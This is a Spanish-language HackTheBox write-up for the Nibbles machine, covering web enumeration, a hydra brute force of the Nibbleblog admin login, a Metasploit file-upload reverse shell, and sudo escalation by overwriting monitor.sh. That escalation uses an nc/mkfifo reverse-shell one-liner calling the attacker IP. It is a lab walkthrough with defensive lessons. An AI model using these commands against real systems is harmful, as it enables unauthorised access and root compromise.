# Nibbles — HackTheBox

<img src="../../../img/writeups/hackthebox-facil-nibbles.svg" width="100%" alt="Nibbles">

**Dificultad:** Fácil | **SO:** Linux | **Fecha:** 30/12/2026 | **Autor:** krinoxx | **Plataforma:** [Nibbles (HackTheBox)](https://app.hackthebox.com/machines/Nibbles)

Máquina fácil de HackTheBox en la que un blog **Nibbleblog** oculto tras un comentario HTML revela un panel de administración vulnerable a **subida arbitraria de ficheros** (CVE-2015-6967). Con credenciales débiles (`admin:nibbles`) se sube un shell PHP y se obtiene ejecución como el usuario `nibbler`. Un permiso de `sudo` sobre un script propio, combinado con que ese script es escribible por el mismo usuario, permite sobrescribirlo con una reverse shell y escalar a `root`.

## Índice
- [Reconocimiento](#reconocimiento)
- [Enumeración web](#enumeración-web)
- [Acceso inicial](#acceso-inicial)
- [Escalada de privilegios](#escalada-de-privilegios)
- [Lecciones aprendidas](#lecciones-aprendidas)
  - [Desde el punto de vista del atacante](#desde-el-punto-de-vista-del-atacante)
  - [Desde el punto de vista del defensor](#desde-el-punto-de-vista-del-defensor)

---

## Reconocimiento

Se lanza un escaneo rápido de todos los puertos TCP con Nmap, con descubrimiento de host desactivado (`-Pn`), sin resolución de DNS (`-n`) y a ritmo alto (`--min-rate 5000`), guardando la salida en formato "grepable" (`-oG allPorts`).

#### Captura 01 — nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn contra todos los puertos TCP

<img src="capturas/01-nmap-allports.png" width="100%">

```
nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 10.129.96.84 -oG allPorts
```

Aparecen abiertos **22/tcp (ssh)** y **80/tcp (http)**. Con esos puertos se lanza un escaneo de versiones y scripts por defecto (`-sCV`).

#### Captura 02 — nmap -sCV dirigido a los puertos 22 y 80

<img src="capturas/02-nmap-targeted.png" width="100%">

```
nmap -sCV -p22,80 10.129.96.84 -oN targeted
```

Se confirma **OpenSSH 7.2p2 (Ubuntu)** en el 22 y **Apache httpd 2.4.18 (Ubuntu)** en el 80, sin título de página detectado por Nmap.

## Enumeración web

Al visitar la raíz del sitio solo aparece un "Hello world!" sin más contenido visible.

#### Captura 03 — Página principal mostrando únicamente "Hello world!"

<img src="capturas/03-web-hello-world.png" width="100%">

Revisando el código fuente de esa página aparece un comentario HTML que delata la existencia de un directorio no enlazado desde ningún sitio.

#### Captura 04 — Código fuente con el comentario "/nibbleblog/ directory. Nothing interesting here!"

<img src="capturas/04-view-source-comment.png" width="100%">

Siguiendo esa pista se accede a `/nibbleblog/`, donde corre un blog con el motor **Nibbleblog** (pie de página "Powered by Nibbleblog").

#### Captura 05 — Blog "Nibbles Yum yum" funcionando con Nibbleblog

<img src="capturas/05-nibbleblog-home.png" width="100%">

Para completar el mapa del sitio se lanza un fuzzing de directorios con `ffuf` contra la raíz de `/nibbleblog/`.

#### Captura 06 — ffuf contra /nibbleblog/ con el diccionario DirBuster medium

<img src="capturas/06-ffuf-dirs.png" width="100%">

```
ffuf -u http://10.129.96.84/nibbleblog/FUZZ -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt -ic -c -t 100
```

Se descubren, entre otros, `admin`, `content`, `plugins`, `themes` y `README`. El directorio `admin` tiene listado activo y expone su estructura interna (panel de administración de Nibbleblog).

#### Captura 07 — Listado de /nibbleblog/admin/ con ajax, controllers, js, kernel, templates y views

<img src="capturas/07-index-admin.png" width="100%">

Conociendo el producto y la versión del motor del blog, se busca en Metasploit un módulo específico para Nibbleblog.

#### Captura 08 — msfconsole: search nibbleblog localiza exploit/multi/http/nibbleblog_file_upload

<img src="capturas/08-msf-search.png" width="100%">

```
search nibbleblog
```

Aparece `exploit/multi/http/nibbleblog_file_upload`, un módulo que explota una subida de ficheros arbitraria en el panel de administración (requiere autenticación). Antes de usarlo hace falta una credencial válida. El propio directorio `content` del blog, sin restricciones de acceso, expone un fichero XML con los usuarios registrados.

#### Captura 09 — /nibbleblog/content/private/users.xml con el usuario admin y una entrada de blacklist por intentos fallidos

<img src="capturas/09-users-xml.png" width="100%">

El fichero confirma que el único usuario es `admin` y muestra además una entrada de `blacklist` con una IP y un contador de fallos, señal de que el panel bloquea IPs tras varios intentos de login erróneos (protección frente a fuerza bruta). Para no repetir ese bloqueo, se construye primero un diccionario reducido con palabras relacionadas con el propio sitio ("Yum", "Powered", "Nibbles"…).

#### Captura 10 — Creación de un diccionario de contraseñas a partir de palabras del propio sitio

<img src="capturas/10-wordlist.png" width="100%">

```
printf 'top\nmain\npowered\nnibbles\n' > pw_dict.txt
```

Con ese diccionario se lanza `hydra` contra el formulario de login del panel (`admin.php`), usando como condición de fallo el mensaje de error que devuelve la página.

#### Captura 11 — hydra -l admin -P pw_dict.txt contra el formulario de login de admin.php

<img src="capturas/11-hydra-bruteforce.png" width="100%">

```
hydra -l admin -P pw_dict.txt 10.129.9.125 http-post-form "/nibbleblog/admin.php:username=^USER^&password=^PASS^:Incorrect username or password."
```

> Esta fuerza bruta se repitió en una instancia relanzada de la máquina (de ahí la IP distinta, `10.129.9.125`), porque el primer intento quedó bloqueado por la propia protección anti-fuerza-bruta del blog (la entrada de `blacklist` vista antes) y hubo que reiniciar la máquina de HackTheBox.

Hydra encuentra la contraseña válida: **`admin:nibbles`**.

## Acceso inicial

Con esas credenciales se configura el módulo de Metasploit localizado antes para subir un shell PHP a través del panel de administración.

#### Captura 12 — Configuración de usuario y contraseña en el módulo nibbleblog_file_upload

<img src="capturas/12-msf-set-creds.png" width="100%">

```
set USERNAME admin
set PASSWORD nibbles
```

A continuación se configuran el payload (una reverse shell en PHP) y los datos de conexión de vuelta hacia la máquina atacante.

#### Captura 13 — Configuración del payload php/reverse_php, LHOST, LPORT y ExitOnSession

<img src="capturas/13-msf-set-payload.png" width="100%">

```
set PAYLOAD php/reverse_php
set LHOST 10.10.15.114
set LPORT 4444
setg ExitOnSession false
exploit -j
```

El exploit sube el fichero malicioso y recibe la conexión, dando una sesión activa en segundo plano.

#### Captura 14 — sessions -i 24: shell interactiva como el usuario nibbler

<img src="capturas/14-msf-session.png" width="100%">

```
sessions -i 24
whoami
```

El resultado confirma acceso como el usuario de bajo privilegio `nibbler`. Desde esa shell se obtiene la primera flag y se revisan los privilegios de `sudo` del usuario.

#### Captura 15 — cat /home/nibbler/user.txt y sudo -l mostrando el permiso NOPASSWD sobre monitor.sh

<img src="capturas/15-user-flag-sudo-l.png" width="100%">

```
cat /home/nibbler/user.txt
sudo -l
```

`sudo -l` muestra que `nibbler` puede ejecutar como `root`, sin contraseña, el script `/home/nibbler/personal/stuff/monitor.sh`.

## Escalada de privilegios

Antes de tocar nada se inspecciona el contenido del script para entender qué hace y si es modificable.

#### Captura 16 — Contenido de monitor.sh, un script de monitorización basado en una plantilla de Tecmint

<img src="capturas/16-monitor-sh-content.png" width="100%">

```
cat monitor.sh
```

El script en sí es un monitor de salud del sistema sin relevancia directa, pero al estar dentro de la carpeta personal de `nibbler` y ser ese mismo usuario quien tiene permiso para ejecutarlo como `root` vía `sudo`, el fichero es escribible por él. Se sobrescribe su contenido con una reverse shell en una línea y se le da permiso de ejecución.

#### Captura 17 — Sobrescritura de monitor.sh con una reverse shell y ejecución vía sudo

<img src="capturas/17-monitor-sh-overwrite.png" width="100%">

```
echo 'rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.15.114 4447 >/tmp/f' > /home/nibbler/personal/stuff/monitor.sh
chmod +x /home/nibbler/personal/stuff/monitor.sh
sudo /home/nibbler/personal/stuff/monitor.sh
```

Al ejecutarlo con `sudo`, el script corre como `root` y dispara la conexión hacia un listener preparado de antemano.

#### Captura 18 — Listener recibiendo la conexión como root y lectura de root.txt

<img src="capturas/18-root-shell.png" width="100%">

```
nc -nlvp 4447
whoami
cd /root
cat root.txt
```

La shell recibida confirma `whoami` → `root`, y se lee la flag final en `/root/root.txt`.

## Lecciones aprendidas

### Desde el punto de vista del atacante

- Un comentario HTML dejado "a propósito" o por descuido puede delatar directorios enteros que el escaneo de puertos no muestra por sí solo: siempre merece la pena mirar el código fuente de la página.
- Identificar el producto y la versión exactos de una aplicación web (aquí, Nibbleblog) permite buscar directamente en Metasploit o en bases de exploits en lugar de probar a ciegas.
- Un fichero de datos interno (`users.xml`) sin control de acceso puede filtrar nombres de usuario e incluso pistas sobre las protecciones existentes (como un contador de bloqueo por IP), información útil para planificar un ataque de fuerza bruta sin disparar el bloqueo.
- `sudo -l` es, de nuevo, el primer paso tras obtener cualquier shell: revela rutas de escalada explícitas sin necesidad de buscar exploits.
- Cuando un permiso de `sudo` apunta a un script dentro del directorio personal del propio usuario, es razonable sospechar que ese fichero es escribible por él y que sobrescribirlo es la vía de explotación.

### Desde el punto de vista del defensor

- No dejar comentarios HTML ni rutas "ocultas" en el código fuente que apunten a paneles de administración o directorios sensibles.
- Mantener actualizado el software de terceros (Nibbleblog) y aplicar los parches de seguridad conocidos para evitar exploits públicos de subida de ficheros.
- Restringir el acceso a ficheros de datos internos de la aplicación (como `users.xml`) para que no sean accesibles directamente vía HTTP.
- Exigir contraseñas robustas en los paneles de administración; una protección anti-fuerza-bruta por IP no sirve de mucho si la contraseña es trivial de adivinar con un diccionario pequeño.
- Evitar entradas de `sudoers` que permitan ejecutar como root un script que el propio usuario puede modificar; si un script debe ejecutarse con privilegios elevados, debe pertenecer y ser escribible únicamente por `root`.

---

*Writeup educativo en entorno controlado.*
